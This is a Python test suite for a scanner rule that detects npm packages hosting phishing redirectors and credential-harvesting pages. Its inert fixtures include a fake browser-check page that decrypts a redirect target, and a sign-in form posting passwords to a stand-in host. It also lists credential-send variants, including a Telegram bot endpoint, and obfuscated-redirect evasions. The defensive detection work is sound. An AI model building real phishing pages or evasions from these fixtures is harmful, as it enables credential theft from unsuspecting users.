"""`static.html-redirector`: version 1's tiny package whose entry is a web page that fetches a
value, decrypts it and redirects the visitor, and version 2's hosted page (step 4 W19): a small
package with an HTML or JavaScript file that navigates to an external URL, holds a password
form that sends, or writes a whole page.

Fixtures are short, inert pages: version 1's in the shape of the `bfvkjmeikpwhqxc` /
`@isla5mic/aasics` template (a made-up dead-drop host, no key, no target), version 2's in the
shapes of `uniswappols` (a fake browser check that redirects through a constant), the
`redirect-*` (beamglea) packages, `m0m0x01d` (a meta refresh) and `govo` (a sign-in page written
by a script; built from the brief's description of it, not read). Every host is under
`example.invalid`; nothing here runs or is served.
"""

import json
import time

from hypothesis import given
from hypothesis import strategies as st

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.rules.artifact import RULES as NPM_ARTIFACT_RULES
from kitsunox.ecosystems.npm.rules.hosted_page import (
    MAX_CODE_FILES,
    MAX_SHAPE_BYTES,
    HtmlRedirector,
    external_host,
    hosted_page,
    html_entries,
    shipped_files,
    value_head,
)
from kitsunox.util.archive import ArtifactTree, OmittedFile

SNAP = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="landing-x", version="1.0.0"),
    publish=PublishInfo(),
    manifest={},
)
PAGE = b"""<!doctype html><html><head><title>Checking your browser</title></head><body>
<script>
  function resolveTarget() {
    return fetch("https://kv.example.invalid/get", { method: "POST", body: "{}" })
      .then(function (r) { return r.json(); })
      .then(function (data) {
        return crypto.subtle.importKey("raw", keyBytes, { name: "AES-CTR" }, false, ["decrypt"])
          .then(function (key) {
            return crypto.subtle.decrypt({ name: "AES-CTR", counter: iv, length: 128 }, key, data);
          });
      });
  }
  resolveTarget().then(function (url) { window.location.replace(url); });
</script></body></html>
"""


def _manifest(**fields: object) -> bytes:
    return json.dumps({"name": "landing-x", "version": "1.0.0", **fields}).encode()


FILES = {"package.json": _manifest(main="index.html"), "index.html": PAGE, "README.md": b"# x"}


def _fire(files: dict[str, bytes], snapshot: VersionSnapshot = SNAP) -> list[str]:
    return [f.rule_id for f in HtmlRedirector().evaluate_artifact(snapshot, files)]


def test_fires_on_the_template() -> None:
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, FILES)
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    assert "`index.html`" in finding.explanation and "3 files" in finding.explanation
    snippets = [e.snippet or "" for e in finding.evidence]
    assert "fetch(" in snippets[0] and "decrypt(" in snippets[1] and "replace(" in snippets[2]
    assert any(r.id == HtmlRedirector.id for r in NPM_ARTIFACT_RULES)


def test_other_forms_of_each_step() -> None:
    page = (
        b"<script>var x = new XMLHttpRequest();"
        b"var t = CryptoJS.AES.decrypt(x.responseText, k).toString();"
        b"location.href = t;</script>"
    )
    files = {"package.json": _manifest(exports="./page.htm"), "page.htm": page}
    assert _fire(files) == ["static.html-redirector"]
    script = b"$.get(u, function (v) { window.location = CryptoJS.Rabbit.decrypt(v, k); });"
    files = {"package.json": _manifest(main="index.html"), "index.html": b"<p>", "app.js": script}
    assert _fire(files) == ["static.html-redirector"]


def _decrypting(files: dict[str, bytes]) -> bool:
    """Whether version 1's template is what is found (v8 finds the same page as one that asks
    a server for its destination, whatever its manifest says)."""
    found = HtmlRedirector().evaluate_artifact(SNAP, files)
    return any("decrypts it" in f.explanation for f in found)


def test_each_step_is_needed_in_one_file() -> None:
    assert _decrypting(FILES)
    for step in (b"fetch(", b"subtle.decrypt(", b"window.location.replace("):
        files = {**FILES, "index.html": PAGE.replace(step, b"noop(")}
        assert not _decrypting(files), step
        # v8: the page still asks a server where to go without the decrypting
        assert bool(_fire(files)) is (step == b"subtle.decrypt("), step
    split = {
        "package.json": _manifest(main="index.html"),
        "index.html": b"<script>fetch(u); location.replace(t);</script>",
        "crypto.js": b"crypto.subtle.decrypt(a, k, d);",
    }
    assert _fire(split) == []


def test_a_page_that_is_not_the_package_s_entry_or_a_bigger_package() -> None:
    assert not _decrypting({**FILES, "package.json": _manifest(main="index.js")})
    assert not _decrypting({**FILES, "package.json": _manifest(main="missing.html")})
    bigger = {**FILES, **{f"dist/chunk-{i}.js": b"x" for i in range(3)}}
    assert not _decrypting(bigger)
    assert _fire({**bigger, **{f"dist/more-{i}.js": b"x" for i in range(6)}}) == []
    assert not _decrypting({**FILES, "package.json": b"not json"})


def test_the_registry_manifest_is_used_without_a_packed_one() -> None:
    files = {"index.html": PAGE}
    snapshot = SNAP.model_copy(update={"manifest": {"main": "./index.html"}})
    (finding,) = HtmlRedirector().evaluate_artifact(snapshot, files)
    assert "decrypts it" in finding.explanation
    # v8: a page that is no entry, but asks a server for its destination
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, files)
    assert "asks `kv.example.invalid` where to go" in finding.explanation


def test_html_entries() -> None:
    files = {"a.html": b"", "b.HTM": b"", "c.js": b""}
    manifest = _manifest(main="a.html", browser="./b.HTM", exports={".": "./c.js"})
    assert html_entries({**files, "package.json": manifest}, {}) == ["a.html", "b.HTM"]
    assert html_entries({**files, "package.json": b"[]"}, {}) == []


def test_version_2() -> None:
    assert HtmlRedirector.version == 8
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, FILES)
    assert finding.rule_version == 8
    assert "unwanted" not in finding.explanation.lower()


# --- Version 2: the hosted page (step 4 W19) -------------------------------------------------

FAKE_CHECK = b"""<!DOCTYPE html><html><head><title>Security Check</title>
<link rel="stylesheet" href="styles.css"></head><body>
<h1>Checking your browser</h1><input type="checkbox" id="botCheck"> I am not a robot
<script src="script.js"></script></body></html>
"""
# uniswappols's shape: the target is a constant, the navigation one variable away.
CHECK_SCRIPT = b"""document.addEventListener('DOMContentLoaded', function() {
    const checkbox = document.getElementById('botCheck');
    const redirectUrl = 'https://landing.example.invalid';
    checkbox.addEventListener('change', function() {
        if (this.checked) {
            setTimeout(() => {
                window.location.href = redirectUrl;
            }, 1000);
        }
    });
});
"""
UNISWAPPOLS = {
    "package.json": _manifest(main="index.html", type="module"),
    "index.html": FAKE_CHECK,
    "script.js": CHECK_SCRIPT,
    "styles.css": b"body { margin: 0; }",
}
# govo's shape (from the brief: a sign-in page as HTML in a .js file): a script writes a whole
# page with a password field and a form that posts it elsewhere.
GOVO_SCRIPT = b"""document.write(`<!DOCTYPE html><html><head><title>Sign in to your account</title>
</head><body><form method="post" action="https://collect.example.invalid/next.php">
<input type="email" name="login"><input type="password" name="passwd">
<input type="submit" value="Sign in"></form></body></html>`);
"""
GOVO = {"package.json": _manifest(main="index.js"), "index.js": GOVO_SCRIPT}
# The beamglea `redirect-*` packages: a script for a page elsewhere to load from a CDN, the
# target two declarations away.
BEAMGLEA = b"""function processAndRedirect() {
    var email = "someone@example.invalid";
    var urlPath = "https://go.example.invalid/AbCdEf";
    var finalUrl = urlPath + "#" + email;
    window.location.href = finalUrl;
}
processAndRedirect();
"""
META = b"""<!DOCTYPE html><html><head><title>Redirecting...</title>
<meta http-equiv="refresh" content="0; url=https://away.example.invalid/"></head>
<body><a href="https://away.example.invalid/">click here</a></body></html>
"""


def _finding(files: dict[str, bytes]) -> str:
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, files)
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    return finding.explanation


def test_navigation_through_a_constant_uniswappols() -> None:
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, UNISWAPPOLS)
    assert "`script.js` sends the visitor to `landing.example.invalid`" in finding.explanation
    assert "held in `redirectUrl`" in finding.explanation and "3 files" in finding.explanation
    navigation, constant = finding.evidence
    assert (navigation.path, navigation.line_start) == ("script.js", 7)
    assert "window.location.href" in (navigation.snippet or "")
    assert constant.line_start == 3 and "landing.example.invalid" in (constant.snippet or "")


def test_a_credential_page_written_by_a_script_govo() -> None:
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, GOVO)
    assert "sends what is typed to `collect.example.invalid`" in finding.explanation
    assert "writes a whole HTML page" in finding.explanation
    assert "(1 file besides `package.json`" in finding.explanation
    assert len(finding.evidence) == 3 and {e.path for e in finding.evidence} == {"index.js"}
    # Each step alone is enough: the form in an HTML file, or the written page alone.
    page = GOVO_SCRIPT.removeprefix(b"document.write(`").removesuffix(b"`);\n")
    assert "password field" in _finding({"package.json": b"{}", "login.html": page})
    assert "writes a whole" in _finding(
        {"index.js": b"var p = '<html><body>Hello</body></html>'; document.writeln(p);"}
    )


def test_beamglea_and_a_meta_refresh() -> None:
    files = {
        "package.json": _manifest(main="beamglea.js"),
        "beamglea.js": BEAMGLEA,
        "notes.txt": b"python redirect_generator.py",  # documentation: not counted
    }
    assert "sends the visitor to `go.example.invalid` (a URL held in `finalUrl`)" in _finding(files)
    assert "(a meta refresh)" in _finding({"package.json": _manifest(), "file.html": META})


def test_a_literal_navigation() -> None:
    for script in (
        b"location.replace('https://x.example.invalid/?q=1');",
        b'window.top.location = "//x.example.invalid";',
        b"<button onclick=\"location.href='https://x.example.invalid'\">go</button>",
        b"self.location = `https://x.example.invalid/${path}`;",
        b"location.assign(\n  'http://x.example.invalid' + window.location.search\n);",
    ):
        assert "(a literal URL)" in _finding({"a.html": script}), script


def test_a_megabyte_bundle_gives_nothing() -> None:
    """The cap on the file is what keeps applications out: the design's three live hits were
    bundles of 0.7-1.4 MB."""
    filler = b"function f(a){return a+1}\n" * (1_000_000 // 26)
    bundle = filler + CHECK_SCRIPT + b"var p = 'x'; " + b'<input type="password">; fetch(u);'
    files = {**UNISWAPPOLS, "script.js": bundle}
    assert len(bundle) > MAX_SHAPE_BYTES and _fire(files) == []
    assert _fire({**UNISWAPPOLS, "script.js": CHECK_SCRIPT.ljust(MAX_SHAPE_BYTES)}) == [
        "static.html-redirector"
    ]
    assert _fire({**UNISWAPPOLS, "script.js": CHECK_SCRIPT.ljust(MAX_SHAPE_BYTES + 1)}) == []


def test_more_than_eight_files_besides_documentation() -> None:
    extra = {f"img/{i}.png": b"\x89PNG" for i in range(MAX_CODE_FILES - 3)}
    assert _fire({**UNISWAPPOLS, **extra}) == ["static.html-redirector"]  # 8
    assert _fire({**UNISWAPPOLS, **extra, "img/x.png": b""}) == []  # 9
    docs = {f"docs/{i}.html": b"" for i in range(20)} | {"README.md": b"", "LICENSE": b""}
    docs |= {"test/a.js": b"", "examples/b.js": b"", "CHANGELOG.md": b"", "a.d.ts": b""}
    assert _fire({**UNISWAPPOLS, **extra, **docs}) == ["static.html-redirector"]
    # A page under docs/ is no hosted page: not read.
    assert _fire({"package.json": _manifest(), "docs/index.html": META, "index.js": b""}) == []
    assert _fire({"package.json": _manifest()}) == []  # nothing but package.json


def test_a_partial_read_s_left_out_files_count() -> None:
    tree = ArtifactTree(
        files=dict(UNISWAPPOLS),
        omitted=tuple(
            OmittedFile(
                path=f"bin/{i}", size=50_000_000, sha256="ab" * 32, mode=0o644, reason="binary"
            )
            for i in range(6)
        ),
    )
    assert len(shipped_files(tree)) == MAX_CODE_FILES + 1
    assert _fire(tree) == []  # type: ignore[arg-type]


def test_what_is_not_a_hosted_page() -> None:
    nothing = (
        # the target from the visitor's query: an open redirect, not a hosted target
        b"const u = new URLSearchParams(window.location.search).get('redir');"
        b"window.location.href = u;",
        b"function go(url) { window.location.href = url; }",
        b"window.location.href = '/login';",
        b"location.href = 'https://localhost:8080/';",
        b"location.href = 'http://127.0.0.1/' + p; top.location = 'http://10.0.0.8/';",
        b"location.href = 'http://intranet/';",
        b"location.href = `https://${host}/x`;",
        b"location.href = config.url; location.replace(getUrl());",
        b"if (location.href == 'https://x.example.invalid') {}",
        b'<meta http-equiv="refresh" content="5">',
        b'<meta http-equiv="refresh" content="0; url=/next.html">',
        b'<meta property="og:url" content="https://x.example.invalid/">',
        # a password field that goes nowhere, and a send without a password
        b'<input type="password" id="p"><script>check(p.value)</script>',
        b"fetch('https://api.example.invalid/login', {body: JSON.stringify({user})});",
        # a password field sent to the page's own host or a computed one: an application's
        # page (the live false positives of the first scan: a CLI's local web UI, an OAuth
        # approval page, an API console, a password-protected page)
        b'<form method="post" action="/oauth/approve"><input type="password" name="p"></form>',
        b'<Form method="post" action="?/add"><input type="password" bind:value={pw}></Form>',
        b'<input type="password" class="bearer">; fetch(`${fullUrl}`, opts); fetch(t);',
        b'<input type="password">; const api = "/v1/login"; fetch(api, {method: "POST"});',
        # a fragment written, not a page
        b"document.write('<p>Hello</p>'); document.write(banner);",
    )
    for text in nothing:
        assert hosted_page("a.html", text.decode()) == (), text
        assert _fire({"a.html": text}) == [], text


def test_value_head() -> None:
    text = "var a = 'https://x.example.invalid'; let b = a + '#'; const c = b; d = c;"
    head = value_head(text, text.index("d = ") + 4)
    assert head is None  # three declarations away
    head = value_head(text, text.index("const c = ") + 10)
    assert head is not None and head.via == ("b", "a") and head.text.startswith("https://x.")
    assert head.at == text.index("'https")
    assert value_head("x = new URL(u)", 4) is None and value_head("x = this.u", 4) is None
    assert value_head("var a = b, c = 'lit'; f(c)", 24) is not None  # a list of declarations
    assert value_head("var a = a; f(a)", 13) is None  # itself: bounded by the hops
    wrapped = value_head("x = (\n  'https://a.example.invalid')", 3)  # parentheses, lines
    assert wrapped is not None and wrapped.text.startswith("https://a.")


def test_external_host() -> None:
    assert external_host("https://Go.Example.Invalid./p") == "go.example.invalid"
    assert external_host("//cdn.example.invalid") == "cdn.example.invalid"
    assert external_host("http://8.8.8.8:80/") == "8.8.8.8"
    # v4 (fix loop F5, R8-23): a substitution in front of a fixed domain is that domain, and
    # literals joined with `+` are read as one
    assert external_host("https://${h}.example.invalid") == "example.invalid"
    assert external_host("ht' + 'tps://x.example.invalid/p'") == "x.example.invalid"
    for head in (
        "https://localhost/",
        "http://app.localhost",
        "http://[::1]/",
        "http://192.168.1.1",
        "http://203.0.113.5",  # TEST-NET-3: reserved, not global
        "http://intranet/",
        "https://${h}/x",  # built whole
        "https://x.${tld}/",
        "/relative",
        "mailto:x@example.invalid",
    ):
        assert external_host(head) is None, head


@given(
    st.lists(
        st.sampled_from(["README.md", "LICENSE", "docs/a.html", "test/b.js", "x.d.ts", "y.map"]),
        max_size=12,
    )
)
def test_documentation_never_changes_the_outcome(docs: list[str]) -> None:
    """Documentation, tests and examples are neither counted nor read."""
    for files in (UNISWAPPOLS, GOVO, {**UNISWAPPOLS, "script.js": b"var x = 1;"}):
        before = _fire(files)
        assert _fire({**files, **dict.fromkeys(docs, META)}) == before


def test_version_1_s_template_is_kept() -> None:
    """The decrypting redirector fires as before, with version 1's explanation, also where
    version 2's scope would not have it (a page and a decrypting script in a 5-file package
    whose navigation target is decrypted, not a literal)."""
    (finding,) = HtmlRedirector().evaluate_artifact(SNAP, FILES)
    assert "fetches a value, decrypts it" in finding.explanation
    (asked,) = hosted_page("index.html", PAGE.decode())  # v8's shape, none of version 2's
    assert asked.says.startswith("asks `kv.example.invalid` where to go")


def test_credential_sends_that_count() -> None:
    """A service that takes the data elsewhere, or a send whose URL is external."""
    field = '<input type="password" name="p">'
    for send, to in (
        ("emailjs.send('service', 'template', params);", "emailjs"),
        ("fetch('https://api.telegram.org/bot123:AA/sendMessage');", "api.telegram.org/bot"),
        ("const hook = 'https://x.example.invalid/h'; fetch(hook, {method: 'POST'});", "x."),
        ("$.ajax({ type: 'POST', url: 'https://x.example.invalid/next', data: d });", "x."),
        ('$.post("//x.example.invalid/p", d);', "x."),
        ("xhr.open('POST', 'https://x.example.invalid/p');", "x."),
        ("navigator.sendBeacon('https://x.example.invalid/b', d);", "x."),
        ("axios.post(`https://x.example.invalid/${id}`, d);", "x."),
        ("form.action = 'https://x.example.invalid/a';", "x."),
        ('<form action="https://x.example.invalid/next.php" method=post>', "x."),
    ):
        explanation = _finding({"login.js": f"{field}{send}".encode()})
        assert f"sends what is typed to `{to}" in explanation, send
    # The send must be in the same file as the field.
    assert _fire({"a.html": field.encode(), "b.js": b"fetch('https://x.example.invalid');"}) == []


OAUTH_HELPER = b"""export function login(clientId, state) {
  window.location.href = `https://github.com/login/oauth/authorize?client_id=${clientId}&state=${state}`;
}
"""


def test_a_library_s_navigation_is_no_hosted_page() -> None:
    # Review fix (v3): a 3-file OAuth helper (`dist/index.js`, `dist/index.mjs`) that sends
    # the visitor to GitHub's authorize URL when the application calls `login` was MEDIUM on
    # every release.
    cjs = OAUTH_HELPER.replace(b"export function login", b"function login") + (
        b"module.exports = { login };\n"
    )
    files = {
        "package.json": _manifest(main="dist/index.js"),
        "dist/index.js": cjs,
        "dist/index.mjs": OAUTH_HELPER,
        "dist/index.d.ts": b"export declare function login(c: string, s: string): void;",
        "README.md": b"# oauth helper",
    }
    assert HtmlRedirector().evaluate_artifact(SNAP, files) == ()
    # The same script with no exports, as a page's script, is still the shape.
    page = {"package.json": _manifest(), "go.js": b"login('x', 'y');\n" + cjs.split(b"module")[0]}
    assert "sends the visitor to `github.com`" in _finding(page)


# --- Version 4 (fix loop F5, 2026-12-24) -------------------------------------------------------

PRINT_HELPER = (
    b'function printElement(el, title) { const win = window.open("", "_blank");'
    b' win.document.write("<html><head><title>" + title + "</title></head><body>"'
    b' + el.innerHTML + "</body></html>"); win.print(); }\nmodule.exports = printElement;\n'
)


def test_a_library_s_page_write_and_credential_send_count_only_at_load() -> None:
    # R8-18: a "print an element" helper an application calls was MEDIUM as a hosted page
    files = {
        "package.json": _manifest(main="index.js"),
        "index.js": PRINT_HELPER,
        "index.d.ts": b"export declare function printElement(el: Element): void;",
        "README.md": b"# print-elem",
    }
    assert _fire(files) == []
    # the same write at the top level of the exporting file runs when a page loads it
    top = PRINT_HELPER + b'document.write("<html><body>hi</body></html>");\n'
    assert "writes a whole HTML page" in _finding({**files, "index.js": top})
    # without exports, as a page's script: still the shape (as v2, v3)
    page = PRINT_HELPER.replace(b"module.exports = printElement;", b"")
    assert "writes a whole HTML page" in _finding({**files, "index.js": page})
    # a credential form in a library sends when its caller asks; at load it is the shape
    form = (
        b'export function mount(el) { el.innerHTML = \'<input type="password" id="p">\';'
        b" el.onsubmit = () => fetch('https://x.example.invalid/l', {method: 'POST'}); }\n"
    )
    assert hosted_page("index.js", form.decode()) == ()
    loaded = form + b"mount(document.body);\n"
    (shape,) = hosted_page("index.js", loaded.decode())
    assert "password field" in shape.says


IIFE_BUILD = b""""use strict";
var GhOauth = (() => {
  var __defProp = Object.defineProperty;
  var __export = (target, all) => {
    for (var name in all) __defProp(target, name, { get: all[name], enumerable: true });
  };
  var __toCommonJS = (mod) => mod;
  var src_exports = {};
  __export(src_exports, { authorize: () => authorize });
  function authorize(id) {
    window.location.href = `https://github.com/login/oauth/authorize?client_id=${id}`;
  }
  return __toCommonJS(src_exports);
})();
"""


def test_an_esbuild_iife_build_is_a_library() -> None:
    # R8-19: tsup's `dist/index.global.js` beside the cjs and esm builds was MEDIUM
    cjs = OAUTH_HELPER.replace(b"export function login", b"function login") + (
        b"module.exports = { login };\n"
    )
    files = {
        "package.json": _manifest(main="dist/index.cjs", unpkg="dist/index.global.js"),
        "dist/index.cjs": cjs,
        "dist/index.js": OAUTH_HELPER,
        "dist/index.global.js": IIFE_BUILD,
        "index.d.ts": b"export {};",
        "README.md": b"",
        "LICENSE": b"",
    }
    assert _fire(files) == []
    # the IIFE that sends the visitor away as it runs is a hosted page
    running = IIFE_BUILD.replace(
        b"  return __toCommonJS", b"  authorize('x');\n  return __toCommonJS"
    )
    assert "sends the visitor to `github.com`" in _finding(
        {**files, "dist/index.global.js": running}
    )


def test_one_export_line_no_longer_hides_a_redirect() -> None:
    # U9-3: v3 skipped any script with an export, so a UMD prologue hid a top-level redirect
    umd = (
        b"(function (root, factory) { if (typeof module === 'object' && module.exports) {"
        b" module.exports = factory(); } else { root.X = factory(); } })(this, function () {"
        b" return {}; });\n"
    )
    for navigation in (
        b"window.location.href = 'https://x.example.invalid/p';",
        b"setTimeout(function () { location.replace('https://x.example.invalid/p'); }, 50);",
        b"window.onload = function () { location.href = 'https://x.example.invalid/p'; };",
        b"document.addEventListener('DOMContentLoaded', () => {"
        b" top.location = '//x.example.invalid'; });",
    ):
        assert "sends the visitor to `x.example.invalid`" in _finding(
            {"index.js": umd + navigation}
        )
    assert (
        _fire({"index.js": umd + b"function go() { location.href = 'https://x.example.invalid'; }"})
        == []
    )


def test_more_navigation_forms_and_built_urls() -> None:
    # R8-23: v2's cheap evasions
    for script in (
        b"location = 'https://x.example.invalid/p';",
        b"location['href'] = 'https://x.example.invalid/p';",
        b'window["location"] = "https://x.example.invalid/p";',
        b"window.open('https://x.example.invalid/p', '_self');",
        b"window.open(target, '_top'); var target = 'https://x.example.invalid/p';",
        b"location.href = atob('aHR0cHM6Ly94LmV4YW1wbGUuaW52YWxpZC9w');",
        b"location.href = 'ht' + 'tps://x.example.invalid/p';",
        b"location.href = `https://${campaign}.x.example.invalid/p`;",
    ):
        assert "x.example.invalid" in _finding({"a.html": b"<script>" + script + b"</script>"}), (
            script
        )
    for script in (
        b"window.open('https://x.example.invalid/p', '_blank');",  # a new window
        b"var location = 'https://x.example.invalid/p';",  # a variable of that name
        b"location == 'https://x.example.invalid/p';",
        b"location.href = atob(token);",
        b"location.href = `https://${host}/p`;",
    ):
        assert _fire({"a.html": b"<script>" + script + b"</script>"}) == [], script


def test_an_svg_page_and_inline_images() -> None:
    # R8-23: an SVG runs its script when a browser opens it
    svg = (
        b"<svg xmlns='http://www.w3.org/2000/svg'><script>"
        b"location.href = 'https://x.example.invalid/'</script></svg>"
    )
    assert "x.example.invalid" in _finding({"badge.svg": svg})
    assert (
        _fire({"badge.svg": b"<svg xmlns='http://www.w3.org/2000/svg'><path d='M0'/></svg>"}) == []
    )
    # inline `data:` images don't count towards the 64 KiB cap
    image = b'<img src="data:image/png;base64,' + b"A" * 70_000 + b'">'
    page = b"<html>" + image + META[META.index(b"<meta") :]
    assert len(page) > MAX_SHAPE_BYTES and "a meta refresh" in _finding({"index.html": page})
    # code past the cap is still a bundle
    assert _fire({"index.html": b"<html>" + b"x" * MAX_SHAPE_BYTES + META}) == []


def test_at_load_is_bounded() -> None:
    # a library's at-load test parses the file once; a crafted one stays quick
    nested = (
        b"module.exports = 1;\n"
        + b"(function(){" * 3000
        + (b"location.href = 'https://x.example.invalid';" + b"})()" * 3000)
    )
    start = time.perf_counter()
    assert len(nested) < MAX_SHAPE_BYTES
    # past `MAX_DEPTH` functions: counts as running
    assert _fire({"index.js": nested}) == ["static.html-redirector"]
    many = (
        b"module.exports = 1;\n"
        + b"function f(){location.href='https://x.example.invalid'}\n" * 1000
    )
    assert _fire({"index.js": many}) == []
    assert time.perf_counter() - start < 5.0
